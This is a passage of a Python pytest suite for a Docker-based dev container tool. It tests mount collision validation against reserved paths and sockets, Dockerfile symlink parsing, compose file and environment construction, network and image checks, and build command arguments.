        validate_container_mounts(mounts, config, docker_mode)
        reserved = docker_mod._reserved_mount_targets(config, docker_mode)
        assert active in reserved
        assert inactive not in reserved

    def test_rejects_reserved_automatic_mount_root(
        self, mock_app_config: AppConfig, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        self._without_runtime_mounts(monkeypatch)
        mount = ContainerMount(tmp_path, Path("/home/dev/mount"))

        with pytest.raises(MountCollisionError, match=r"conflict path: /home/dev/mount"):
            validate_container_mounts((mount,), mock_app_config, DockerMode.NONE)

    def test_rejects_duplicate_user_target(
        self, mock_app_config: AppConfig, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        self._without_runtime_mounts(monkeypatch)
        first = ContainerMount(tmp_path / "first", Path("/container/shared"))
        second = ContainerMount(tmp_path / "second", Path("/container/shared"))
        first.source.mkdir()
        second.source.mkdir()

        with pytest.raises(MountCollisionError) as exc_info:
            validate_container_mounts((first, second), mock_app_config, DockerMode.NONE)

        assert str(first.source) in str(exc_info.value)
        assert str(second.source) in str(exc_info.value)
        assert "conflict path: /container/shared" in str(exc_info.value)

    def test_rejects_active_shell_mount_target(
        self, mock_app_config: AppConfig, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        monkeypatch.setattr(
            docker_mod,
            "get_shell_mount_args",
            MagicMock(return_value=["-v", "/host/.zshrc:/home/dev/.zshrc.local:ro"]),
        )

        with pytest.raises(MountCollisionError, match=r"conflict path: /home/dev/\.zshrc\.local"):
            validate_container_mounts(
                (ContainerMount(tmp_path, Path("/home/dev/.zshrc.local")),),
                mock_app_config,
                DockerMode.NONE,
            )

    def test_rejects_image_claude_symlink_target(
        self, mock_app_config: AppConfig, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        self._without_runtime_mounts(monkeypatch)

        with pytest.raises(MountCollisionError, match=r"conflict path: /home/dev/\.claude"):
            validate_container_mounts(
                (ContainerMount(tmp_path, Path("/home/dev/.config/claude")),),
                mock_app_config,
                DockerMode.NONE,
            )

    def test_rejects_image_claude_alias_subtree(
        self, mock_app_config: AppConfig, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        self._without_runtime_mounts(monkeypatch)
        mounts = resolve_container_mounts((f"{tmp_path}:/home/dev/.config/claude/skills",))

        with pytest.raises(MountCollisionError, match=r"conflict path: /home/dev/\.claude/skills"):
            validate_container_mounts(mounts, mock_app_config, DockerMode.NONE)

    def test_rejects_unoccupied_child_of_image_claude_alias(
        self, mock_app_config: AppConfig, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        self._without_runtime_mounts(monkeypatch)
        mounts = resolve_container_mounts((f"{tmp_path}:/home/dev/.config/claude/custom",))

        assert mounts[0].target == Path("/home/dev/.claude/custom")
        with pytest.raises(MountCollisionError, match=r"inside host bind /home/dev/\.claude"):
            validate_container_mounts(mounts, mock_app_config, DockerMode.NONE)

    @pytest.mark.parametrize(
        "target",
        [
            "/run/djinn/audio/native",
            "/var/run/djinn/audio/native",
        ],
    )
    def test_rejects_active_audio_socket_target_and_alias(
        self,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
        tmp_path: Path,
        target: str,
    ) -> None:
        pulse_dir = tmp_path / "pulse"
        pulse_dir.mkdir()
        pulse_socket = pulse_dir / "native"
        server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        server.bind(str(pulse_socket))
        monkeypatch.setenv("XDG_RUNTIME_DIR", str(tmp_path))
        monkeypatch.setattr(docker_mod, "get_shell_mount_args", MagicMock(return_value=[]))

        try:
            with pytest.raises(
                MountCollisionError,
                match=re.escape("conflict path: /run/djinn/audio"),
            ):
                validate_container_mounts(
                    resolve_container_mounts((f"{tmp_path}:{target}",)),
                    mock_app_config,
                    DockerMode.NONE,
                )
        finally:
            server.close()

    @pytest.mark.parametrize(
        "target",
        [
            "/run/djinn/dbus/bus",
            "/var/run/djinn/dbus/bus",
        ],
    )
    def test_rejects_active_dbus_socket_target_and_alias(
        self,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
        tmp_path: Path,
        target: str,
    ) -> None:
        bus_socket = tmp_path / "bus"
        server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        server.bind(str(bus_socket))
        monkeypatch.setenv("XDG_RUNTIME_DIR", str(tmp_path))
        monkeypatch.setattr(docker_mod, "get_shell_mount_args", MagicMock(return_value=[]))

        try:
            with pytest.raises(
                MountCollisionError,
                match=re.escape("conflict path: /run/djinn/dbus"),
            ):
                validate_container_mounts(
                    resolve_container_mounts((f"{tmp_path}:{target}",)),
                    mock_app_config,
                    DockerMode.NONE,
                )
        finally:
            server.close()

    def test_rejects_parent_of_active_audio_socket_through_var_run_alias(
        self, mock_app_config: AppConfig, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        pulse_dir = tmp_path / "pulse"
        pulse_dir.mkdir()
        pulse_socket = pulse_dir / "native"
        server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        server.bind(str(pulse_socket))
        monkeypatch.setenv("XDG_RUNTIME_DIR", str(tmp_path))
        monkeypatch.setattr(docker_mod, "get_shell_mount_args", MagicMock(return_value=[]))

        try:
            with pytest.raises(
                MountCollisionError,
                match=r"conflict path: /run/djinn-git-agent",
            ):
                validate_container_mounts(
                    resolve_container_mounts((f"{tmp_path}:/var/run",)),
                    mock_app_config,
                    DockerMode.NONE,
                )
        finally:
            server.close()

    def test_allows_audio_target_when_audio_socket_is_absent(
        self, mock_app_config: AppConfig, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        monkeypatch.setenv("XDG_RUNTIME_DIR", str(tmp_path))
        monkeypatch.setattr(docker_mod, "get_shell_mount_args", MagicMock(return_value=[]))

        validate_container_mounts(
            (ContainerMount(tmp_path, Path("/run/user/1000/pulse/native")),),
            mock_app_config,
            DockerMode.NONE,
        )

    @pytest.mark.parametrize(
        ("docker_mode", "target"),
        [
            (DockerMode.NONE, Path("/var/run/docker.sock")),
            (DockerMode.NONE, Path("/run/docker.sock")),
            (DockerMode.AGENT, Path("/var/run/docker.sock")),
            (DockerMode.AGENT, Path("/run/docker.sock")),
        ],
    )
    def test_allows_docker_socket_target_without_direct_socket(
        self,
        docker_mode: DockerMode,
        target: Path,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
        tmp_path: Path,
    ) -> None:
        self._without_runtime_mounts(monkeypatch)

        validate_container_mounts(
            (ContainerMount(tmp_path, target),),
            mock_app_config,
            docker_mode,
        )

    def test_rejects_docker_socket_in_direct_mode(
        self, mock_app_config: AppConfig, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        self._without_runtime_mounts(monkeypatch)

        with pytest.raises(MountCollisionError, match=r"conflict path: /run/docker\.sock"):
            validate_container_mounts(
                (ContainerMount(tmp_path, Path("/var/run/docker.sock")),),
                mock_app_config,
                DockerMode.DIRECT,
            )

    def test_rejects_docker_socket_symlink_alias_in_direct_mode(
        self, mock_app_config: AppConfig, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        self._without_runtime_mounts(monkeypatch)

        with pytest.raises(MountCollisionError, match=r"conflict path: /run/docker\.sock"):
            validate_container_mounts(
                (ContainerMount(tmp_path, Path("/run/docker.sock")),),
                mock_app_config,
                DockerMode.DIRECT,
            )

    @pytest.mark.parametrize("include_packages", [True, False])
    def test_rejects_ancestor_of_direct_socket_alias(
        self,
        include_packages: bool,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
        tmp_path: Path,
    ) -> None:
        self._without_runtime_mounts(monkeypatch)

        # /var now covers the package mount before the socket aliases. Removing
        # that unrelated reservation still exercises the alias collision below.
        if not include_packages:
            monkeypatch.setattr(
                docker_mod,
                "_COMPOSE_DEV_MOUNT_TARGETS",
                {
                    target: kind
                    for target, kind in docker_mod._COMPOSE_DEV_MOUNT_TARGETS.items()
                    if target != Path("/var/lib/djinn-packages")
                },
            )
        conflict = "/var/lib/djinn-packages" if include_packages else "/run/djinn-git-agent"
        with pytest.raises(MountCollisionError, match=f"conflict path: {conflict}"):
            validate_container_mounts(
                (ContainerMount(tmp_path, Path("/var")),),
                mock_app_config,
                DockerMode.DIRECT,
                shell_args=[],
            )

    @pytest.mark.parametrize("workspace", ["projects", "aimi"])
    def test_static_targets_match_the_dev_compose_volume_anchor(self, workspace: str) -> None:
        compose_lines = (Path(__file__).parents[1] / "docker-compose.yml").read_text().splitlines()
        anchor_start = compose_lines.index("x-common-volumes: &common-volumes")
        anchor_end = compose_lines.index("x-common-environment: &common-environment")
        dev_start = compose_lines.index("  dev:")
        networks_start = compose_lines.index("networks:")
        targets: list[Path] = []
        workspace_target = Path("/home/dev") / workspace
        for line in compose_lines[anchor_start + 1 : anchor_end]:
            if not line.strip().startswith("- "):
                continue
            line = line.replace(
                "${DJINN_WORKSPACE_TARGET:-/home/dev/projects}", str(workspace_target)
            )
            match = re.fullmatch(r"\s*-\s+.*:(/[^:\s]+)(?::(?:ro|rw))?", line)
            assert match is not None, f"Unexpected Compose mount: {line}"
            assert "$" not in match.group(1), f"Unresolved Compose target: {line}"
            targets.append(Path(match.group(1)))

        anchor_lines = compose_lines[anchor_start + 1 : anchor_end]
        _assert_compose_anchor_uses_short_form(anchor_lines)
        assert "    volumes: *common-volumes" in compose_lines[dev_start:networks_start]
        assert targets.count(workspace_target) == 1
        assert tuple(t for t in targets if t != workspace_target) == tuple(
            docker_mod._COMPOSE_DEV_MOUNT_TARGETS
        )

    def test_compose_anchor_watcher_rejects_reordered_long_form(self) -> None:
        with pytest.raises(AssertionError):
            _assert_compose_anchor_uses_short_form(
                ["    - source: /tmp", "      type: bind", "      target: /mnt"]
            )

    @pytest.mark.parametrize("flags", ["-s", "-sfn", "-snf", "-sf", "-sfT", "--symbolic"])
    def test_dockerfile_symlink_parser_accepts_all_symlink_flag_forms(self, flags: str) -> None:
        assert _parse_dockerfile_symlink_line(f"RUN ln {flags} ~/.claude ~/.config/claude") == [
            ("~/.claude", "~/.config/claude")
        ]

    def test_dockerfile_symlink_parser_checks_every_ln_on_a_line(self) -> None:
        assert _parse_dockerfile_symlink_line(
            "RUN ln --force --symbolic ~/.claude ~/.config/claude "
            "&& ln --relative -s /home/dev/.sample-agent /home/dev/.sample-agent"
        ) == [
            ("~/.claude", "~/.config/claude"),
            ("/home/dev/.sample-agent", "/home/dev/.sample-agent"),
        ]
        assert _parse_dockerfile_symlink_line(
            "RUN ln -s ~/.sample-agent /tmp/g || ln -s ~/.claude /srv/claude"
        ) == [("~/.sample-agent", "/tmp/g"), ("~/.claude", "/srv/claude")]

    def test_dockerfile_aliases_of_reserved_paths_are_reserved(
        self, mock_app_config: AppConfig
    ) -> None:
        dockerfile = (Path(__file__).parents[1] / "Dockerfile").read_text()
        reserved = set(docker_mod._reserved_mount_targets(mock_app_config, DockerMode.NONE))

        assert _assert_dockerfile_aliases_are_reserved(dockerfile, reserved) == 2

    def test_dockerfile_alias_guard_rejects_alias_of_reserved_descendant(
        self, mock_app_config: AppConfig
    ) -> None:
        reserved = set(docker_mod._reserved_mount_targets(mock_app_config, DockerMode.NONE))

        with pytest.raises(AssertionError, match="source/ancestor"):
            _assert_dockerfile_aliases_are_reserved(
                "RUN ln -sfn ~/.config ~/cfg\n",
                reserved,
            )

    def test_dockerfile_alias_guard_checks_aliases_outside_home(
        self, mock_app_config: AppConfig
    ) -> None:
        reserved = set(docker_mod._reserved_mount_targets(mock_app_config, DockerMode.NONE))

        with pytest.raises(AssertionError, match="alias /srv/claude"):
            _assert_dockerfile_aliases_are_reserved(
                "RUN ln -sfn ~/.claude /srv/claude\n",
                reserved,
            )

    def test_dockerfile_alias_guard_uses_prefix_reservations(
        self, mock_app_config: AppConfig
    ) -> None:
        reserved = set(docker_mod._reserved_mount_targets(mock_app_config, DockerMode.NONE))

        assert (
            _assert_dockerfile_aliases_are_reserved(
                "RUN ln -sfn ~/.claude ~/.config/claude/plugins\n",
                reserved,
            )
            == 1
        )

    def test_dockerfile_alias_guard_rejects_empty_match(self, mock_app_config: AppConfig) -> None:
        reserved = set(docker_mod._reserved_mount_targets(mock_app_config, DockerMode.NONE))

        with pytest.raises(AssertionError, match="matched no symlink lines"):
            _assert_dockerfile_aliases_are_reserved("# no links\n", reserved)

    @pytest.mark.parametrize("workspace", ["projects", "aimi"])
    def test_dev_service_keeps_its_compose_working_dir(self, workspace: str) -> None:
        """Without a mount no ``--workdir`` is passed, so this line decides where
        a plain ``djinn start`` lands. Deleting it would silently move every
        mount-less start from the selected workspace to the image default /home/dev.
        """
        compose_lines = (Path(__file__).parents[1] / "docker-compose.yml").read_text().splitlines()
        dev_start = compose_lines.index("  dev:")
        networks_start = compose_lines.index("networks:")
        dev_block = "\n".join(compose_lines[dev_start:networks_start])

        expression = "${DJINN_WORKSPACE_TARGET:-/home/dev/projects}"
        assert f"working_dir: {expression}" in dev_block
        compose = yaml.safe_load("\n".join(compose_lines))
        dev = compose["services"]["dev"]
        workspace_binds = [v for v in dev["volumes"] if v.startswith("${CODE_DIR:")]
        assert len(workspace_binds) == 1
        target = workspace_binds[0].split("}:", 1)[1]
        assert target == dev["working_dir"] == expression
        assert target.replace(expression, f"/home/dev/{workspace}") == f"/home/dev/{workspace}"


class TestEnsureNetwork:
    """Tests for ensure_network function."""

    @patch("djinn_in_a_box.core.docker._docker_inspect")
    def test_network_already_exists(self, mock_inspect: MagicMock) -> None:
        """Test returns True when network already exists."""
        mock_inspect.return_value = True
        result = ensure_network()
        assert result is True

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    @patch("djinn_in_a_box.core.docker._docker_inspect")
    def test_creates_network(self, mock_inspect: MagicMock, mock_run: MagicMock) -> None:
        """Test creates network and returns True."""
        mock_inspect.return_value = False
        mock_run.return_value = MagicMock(returncode=0)
        result = ensure_network()
        assert result is True
        mock_run.assert_called_once()
        call_args = mock_run.call_args[0][0]
        assert docker_mod.DOCKER_EXECUTABLE in call_args
        assert "network" in call_args
        assert "create" in call_args

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    @patch("djinn_in_a_box.core.docker._docker_inspect")
    def test_create_network_fails(self, mock_inspect: MagicMock, mock_run: MagicMock) -> None:
        """Test returns False when network creation fails."""
        mock_inspect.return_value = False
        mock_run.return_value = MagicMock(returncode=1)
        result = ensure_network()
        assert result is False


class TestWorkflowImageCompatibility:
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_accepts_publisher_label(self, run: MagicMock) -> None:
        run.return_value = MagicMock(returncode=0, stdout="2\n")

        assert workflow_image_compatible() is WorkflowImageCompatibility.COMPATIBLE
        assert run.call_args.args[0] == [
            docker_mod.DOCKER_EXECUTABLE,
            "image",
            "inspect",
            "djinn-in-a-box:latest",
            "--format",
            '{{ index .Config.Labels "djinn.workflow.publisher" }}',
        ]

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_rejects_previous_publisher_label(self, run: MagicMock) -> None:
        run.return_value = MagicMock(returncode=0, stdout="1\n")

        assert workflow_image_compatible() is WorkflowImageCompatibility.INCOMPATIBLE

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_rejects_unlabelled_image_content_free(self, run: MagicMock) -> None:
        run.return_value = MagicMock(returncode=0, stdout="")

        assert workflow_image_compatible() is WorkflowImageCompatibility.INCOMPATIBLE

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_missing_image_is_distinguished_from_an_unreachable_daemon(
        self, run: MagicMock
    ) -> None:
        run.side_effect = (
            MagicMock(
                returncode=1, stdout="", stderr="Error: No such image: djinn-in-a-box:latest"
            ),
            MagicMock(returncode=0, stdout=""),
        )

        assert workflow_image_compatible() is WorkflowImageCompatibility.MISSING
        assert run.call_args_list[1].args[0] == [docker_mod.DOCKER_EXECUTABLE, "info"]

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_inspect_failure_is_unknown_when_daemon_is_unreachable(self, run: MagicMock) -> None:
        run.side_effect = (
            MagicMock(
                returncode=1, stdout="", stderr="Error: No such image: djinn-in-a-box:latest"
            ),
            MagicMock(returncode=1, stdout=""),
        )

        assert workflow_image_compatible() is WorkflowImageCompatibility.UNKNOWN

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_storage_failure_is_unknown_even_with_a_reachable_daemon(self, run):
        run.side_effect = (
            subprocess.CompletedProcess([], 1, "", "open metadata: no such file or directory"),
            subprocess.CompletedProcess([], 0, "", ""),
        )
        assert workflow_image_compatible() is WorkflowImageCompatibility.UNKNOWN

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_inspect_timeout_is_unknown_and_bounded(self, run: MagicMock) -> None:
        run.side_effect = subprocess.TimeoutExpired(cmd="docker", timeout=10)

        assert workflow_image_compatible() is WorkflowImageCompatibility.UNKNOWN
        assert run.call_args.kwargs["timeout"] == 10.0


class TestGetComposeFiles:
    """Tests for get_compose_files function."""

    @patch("djinn_in_a_box.core.docker.get_project_root")
    def test_without_docker(self, mock_root: MagicMock) -> None:
        """Test returns only base compose file when docker_mode=NONE."""
        mock_root.return_value = Path("/project")
        files = get_compose_files(DockerMode.NONE)
        assert len(files) == 6
        assert files[:2] == ["-p", "djinn-in-a-box"]
        assert files[2] == "-f"
        assert "docker-compose.yml" in files[3]
        assert "docker-compose.agent-docker.yml" not in str(files)

    @patch("djinn_in_a_box.core.docker.get_project_root")
    def test_with_docker(self, mock_root: MagicMock) -> None:
        """Test returns both compose files when docker_mode=PROXY."""
        mock_root.return_value = Path("/project")
        files = get_compose_files(DockerMode.AGENT)
        assert len(files) == 8
        assert files[:2] == ["-p", "djinn-in-a-box"]
        assert files.count("-f") == 3
        # Check both files are present
        file_paths = [f for f in files if f != "-f"]
        assert any("docker-compose.yml" in f for f in file_paths)
        assert any("docker-compose.agent-docker.yml" in f for f in file_paths)

    @patch("djinn_in_a_box.core.docker.get_project_root")
    def test_with_docker_direct(self, mock_root: MagicMock) -> None:
        """Test returns docker-direct compose file when docker_mode=DIRECT."""
        mock_root.return_value = Path("/project")
        files = get_compose_files(DockerMode.DIRECT)
        assert len(files) == 8
        assert files[:2] == ["-p", "djinn-in-a-box"]
        file_paths = [f for f in files if f != "-f"]
        assert any("docker-compose.yml" in f for f in file_paths)
        assert any("docker-compose.docker-direct.yml" in f for f in file_paths)

    @patch("djinn_in_a_box.core.docker.get_project_root")
    def test_explicit_project_keeps_identity_substitution(
        self, mock_root: MagicMock, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        mock_root.return_value = Path("/project")
        monkeypatch.setattr(docker_mod, "COMPOSE_PROJECT", "djinn-test")

        files = get_compose_files()

        assert files[:2] == ["-p", "djinn-test"]
        compose = yaml.safe_load((Path(__file__).parents[1] / "docker-compose.yml").read_text())
        assert compose["name"] == "djinn-in-a-box"


class TestBuildComposeEnv:
    """Tests for docker compose host interpolation environment."""

    @pytest.mark.parametrize("workspace", ["projects", "aimi", None])
    def test_workspace_env_selects_compose_mount_and_cwd(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
        workspace: str | None,
    ) -> None:
        config = (
            AppConfig.model_validate({"code_dir": tmp_path, "workspace": workspace})
            if workspace is not None
            else None
        )
        monkeypatch.setenv("CODE_DIR", "/stale/source")
        monkeypatch.setenv("DJINN_WORKSPACE_TARGET", "/stale/target")
        env = build_compose_env(config)
        host_env = docker_mod._compose_host_env(config)
        expected_target = {
            "projects": "/home/dev/projects",
            "aimi": "/home/dev/aimi",
            None: "/home/dev/projects",
        }[workspace]
        expected_source = str(tmp_path if config is not None else Path.home())
        assert env["CODE_DIR"] == host_env["CODE_DIR"] == expected_source
        assert (
            env["DJINN_WORKSPACE_TARGET"] == host_env["DJINN_WORKSPACE_TARGET"] == expected_target
        )
        compose = yaml.safe_load((Path(__file__).parents[1] / "docker-compose.yml").read_text())
        dev = compose["services"]["dev"]
        workspace_binds = [v for v in dev["volumes"] if v.startswith("${CODE_DIR:")]
        assert len(workspace_binds) == 1
        expression = "${DJINN_WORKSPACE_TARGET:-/home/dev/projects}"
        assert workspace_binds[0].endswith(f":{expression}")
        assert dev["working_dir"] == expression
        assert workspace_binds[0].replace(
            "${CODE_DIR:?Run 'djinn init' to set CODE_DIR}", host_env["CODE_DIR"]
        ).replace(expression, host_env["DJINN_WORKSPACE_TARGET"]) == (
            f"{expected_source}:{expected_target}"
        )
        assert (
            dev["working_dir"].replace(expression, host_env["DJINN_WORKSPACE_TARGET"])
            == expected_target
        )

    def test_sets_terminal_width_when_output_is_tty(self, tmp_path: Path) -> None:
        config = AppConfig(code_dir=tmp_path)
        stdout = MagicMock()
        stdout.isatty.return_value = True
        stderr = MagicMock()
        stderr.isatty.return_value = False

        with (
            patch("djinn_in_a_box.core.docker.sys.stdout", stdout),
            patch("djinn_in_a_box.core.docker.sys.stderr", stderr),
            patch(
                "djinn_in_a_box.core.docker.shutil.get_terminal_size",
                return_value=os.terminal_size((123, 40)),
            ),
        ):
            env = build_compose_env(config)

        assert env["DJINN_TERM_WIDTH"] == "123"

    def test_does_not_set_terminal_width_without_tty(self, tmp_path: Path) -> None:
        config = AppConfig(code_dir=tmp_path)
        stdout = MagicMock()
        stdout.isatty.return_value = False
        stderr = MagicMock()
        stderr.isatty.return_value = False

        with (
            patch("djinn_in_a_box.core.docker.sys.stdout", stdout),
            patch("djinn_in_a_box.core.docker.sys.stderr", stderr),
            patch(
                "djinn_in_a_box.core.docker.shutil.get_terminal_size",
                return_value=os.terminal_size((80, 24)),
            ) as get_terminal_size,
        ):
            env = build_compose_env(config)

        assert "DJINN_TERM_WIDTH" not in env
        get_terminal_size.assert_not_called()


class TestGetShellMountArgs:
    """Tests for get_shell_mount_args function."""

    def test_skip_mounts_true(self, tmp_path: Path) -> None:
        """Test returns empty list when skip_mounts=True."""
        config = AppConfig(
            code_dir=tmp_path,
            shell=ShellConfig(skip_mounts=True),
        )
        args = get_shell_mount_args(config)
        assert args == []

    def test_no_files_exist(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        """Test returns empty list when no shell files exist."""
        # Use a fake home that has no shell files
        fake_home = tmp_path / "empty_home"
        fake_home.mkdir()
        monkeypatch.setattr(Path, "home", lambda: fake_home)

        config = AppConfig(code_dir=tmp_path)
        args = get_shell_mount_args(config)
        assert args == []

    def test_zshrc_mount(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        """Test mounts .zshrc when it exists."""
        fake_home = tmp_path / "home"
        fake_home.mkdir()
        zshrc = fake_home / ".zshrc"
        zshrc.write_text("# zshrc")
        monkeypatch.setattr(Path, "home", lambda: fake_home)

        config = AppConfig(code_dir=tmp_path)
        args = get_shell_mount_args(config)
        assert "-v" in args
        assert any(".zshrc:/home/dev/.zshrc.local:ro" in arg for arg in args)

    def test_missing_configured_omp_theme_warns_and_skips(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """An explicitly configured but missing theme must warn, not vanish silently."""
        fake_home = tmp_path / "home"
        fake_home.mkdir()
        monkeypatch.setattr(Path, "home", lambda: fake_home)

        config = AppConfig(
            code_dir=tmp_path,
            shell=ShellConfig(omp_theme_path=tmp_path / "missing-theme.json"),
        )
        with patch("djinn_in_a_box.core.docker.warning") as mock_warn:
            args = get_shell_mount_args(config)
        assert not any("omp" in a for a in args)
        mock_warn.assert_called_once()
        assert "missing-theme.json" in mock_warn.call_args[0][0]

    def test_custom_omp_theme_path(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        """Test mounts custom OMP theme when specified and exists."""
        fake_home = tmp_path / "home"
        fake_home.mkdir()
        theme_file = fake_home / "custom-theme.json"
        theme_file.write_text("{}")
        monkeypatch.setattr(Path, "home", lambda: fake_home)

        config = AppConfig(
            code_dir=tmp_path,
            shell=ShellConfig(omp_theme_path=theme_file),
        )
        args = get_shell_mount_args(config)
        assert "-v" in args
        assert any(".zsh-theme.omp.json:ro" in arg for arg in args)


class TestIsContainerRunning:
    """Tests for is_container_running function."""

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_container_running(self, mock_run: MagicMock) -> None:
        """Test returns True when container is running."""
        mock_run.return_value = MagicMock(
            returncode=0,
            stdout="djinn-agent-docker\n",
        )
        assert is_container_running("djinn-agent-docker") is True

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_container_not_running(self, mock_run: MagicMock) -> None:
        """Test returns False when container is not running."""
        mock_run.return_value = MagicMock(
            returncode=0,
            stdout="",
        )
        assert is_container_running("djinn-agent-docker") is False

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_partial_match_rejected(self, mock_run: MagicMock) -> None:
        """Test partial name matches are rejected."""
        mock_run.return_value = MagicMock(
            returncode=0,
            stdout="djinn-agent-docker-2\n",
        )
        assert is_container_running("djinn-agent-docker") is False


class TestGetRunningContainers:
    """Tests for get_running_containers function."""

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_returns_container_list(self, mock_run: MagicMock) -> None:
        """Test returns list of running containers."""
        mock_run.return_value = MagicMock(
            returncode=0,
            stdout="djinn\ndjinn-agent-docker\n",
        )
        containers = get_running_containers()
        assert containers is not None
        assert "djinn" in containers
        assert "djinn-agent-docker" in containers

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_returns_unknown_on_error(self, mock_run: MagicMock) -> None:
        """A failed probe must stay distinct from an empty container list."""
        mock_run.return_value = MagicMock(returncode=1, stdout="")
        containers = get_running_containers()
        assert containers is None


class TestDeleteVolumes:
    """Tests for delete_volumes function."""

    @patch("djinn_in_a_box.core.docker.delete_volume")
    def test_deletes_multiple_volumes(self, mock_delete: MagicMock) -> None:
        """Test deletes multiple volumes and returns status dict."""
        mock_delete.side_effect = [True, False, True]
        volumes = ["vol1", "vol2", "vol3"]
        results = delete_volumes(volumes)
        assert results == {"vol1": True, "vol2": False, "vol3": True}
        assert mock_delete.call_count == 3


class TestComposeBuild:
    """Tests for compose_build function."""

    def test_agent_args_sorted_before_targets(self, monkeypatch, mock_app_config):
        monkeypatch.setattr(docker_mod, "get_project_root", lambda: Path("/project"))
        run = MagicMock(return_value=docker_mod.RunResult(returncode=0))
        monkeypatch.setattr(docker_mod, "_run_streamed", run)
        compose_build(
            mock_app_config,
            no_cache=True,
            agent_args={
                "OPENCODE_VERSION": "1.18.40",
                "CODEX_VERSION": "0.161.0",
                "CLAUDE_CODE_VERSION": "2.1.300",
            },
        )
        argv = run.call_args.args[0]
        assert argv[argv.index("--no-cache") + 1 :] == [
            "--set",
            "dev.args.CLAUDE_CODE_VERSION=2.1.300",
            "--set",
            "dev.args.CODEX_VERSION=0.161.0",
            "--set",
            "dev.args.OPENCODE_VERSION=1.18.40",
            "dev",
            "dbus-helper",
        ]

    @pytest.mark.parametrize("agent_args", [None, {}])
    def test_without_agent_args_argv_is_unchanged(self, monkeypatch, agent_args):
        monkeypatch.delenv("DJINN_BUILD_NETWORK", raising=False)
        monkeypatch.delenv("DJINN_BUILD_PROGRESS", raising=False)
        monkeypatch.setattr(docker_mod, "get_project_root", lambda: Path("/project"))
        run = MagicMock(return_value=docker_mod.RunResult(returncode=0))
        monkeypatch.setattr(docker_mod, "_run_streamed", run)
        compose_build(agent_args=agent_args)
        assert run.call_args.args[0] == [
            docker_mod.DOCKER_EXECUTABLE,
            "buildx",
            "bake",
            "-f",
            "/project/docker-compose.yml",
            "-f",
            "/project/docker-compose.desktop.yml",
            "--progress",
            "plain",
            "--load",
            "dev",
            "dbus-helper",
        ]

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_build_success(self, mock_run: MagicMock, mock_root: MagicMock) -> None:
        """Test returns successful RunResult."""
        mock_root.return_value = Path("/project")
        mock_run.return_value = MagicMock(
            returncode=0,
            stdout="Building...",
            stderr="",
        )
        result = compose_build()
        assert result.success is True
        cmd = mock_run.call_args[0][0]
        assert cmd[:3] == [docker_mod.DOCKER_EXECUTABLE, "buildx", "bake"]

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_build_no_cache(self, mock_run: MagicMock, mock_root: MagicMock) -> None:
        """Test includes --no-cache flag when requested."""
        mock_root.return_value = Path("/project")
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")
        compose_build(no_cache=True)
        cmd = mock_run.call_args[0][0]
        assert "--no-cache" in cmd


class TestStreamedBuildPath:
    """`djinn build` streams: the log must appear while the build runs.

    A captured build says nothing until the process exits — which is precisely the
    moment a stalled build has nothing left to tell you. These pin the streaming
    contract and the result contract that comes with it.
    """

    @patch("djinn_in_a_box.core.docker.get_project_root", return_value=Path("/project"))
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_build_inherits_stdio_and_returns_no_output(
        self, mock_run: MagicMock, _root: MagicMock
    ) -> None:
        mock_run.return_value = MagicMock(returncode=0)
        result = compose_build()
        kwargs = mock_run.call_args.kwargs
        # Nothing may be piped: any redirection puts the log back into a buffer.
        assert "capture_output" not in kwargs
        assert "stdout" not in kwargs
        assert "stderr" not in kwargs
        # An inherited terminal stdin lets a prompt masquerade as a hang.
        assert kwargs["stdin"] == subprocess.DEVNULL
        # The log already went to the terminal, so the result carries none of it.
        assert result.stdout == ""
        assert result.stderr == ""

    @patch("djinn_in_a_box.core.docker.get_project_root", return_value=Path("/project"))
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_missing_docker_binary_keeps_exit_code_127(
        self, mock_run: MagicMock, _root: MagicMock
    ) -> None:
        """Streaming must not cost the spawn-failure contract of the captured path.

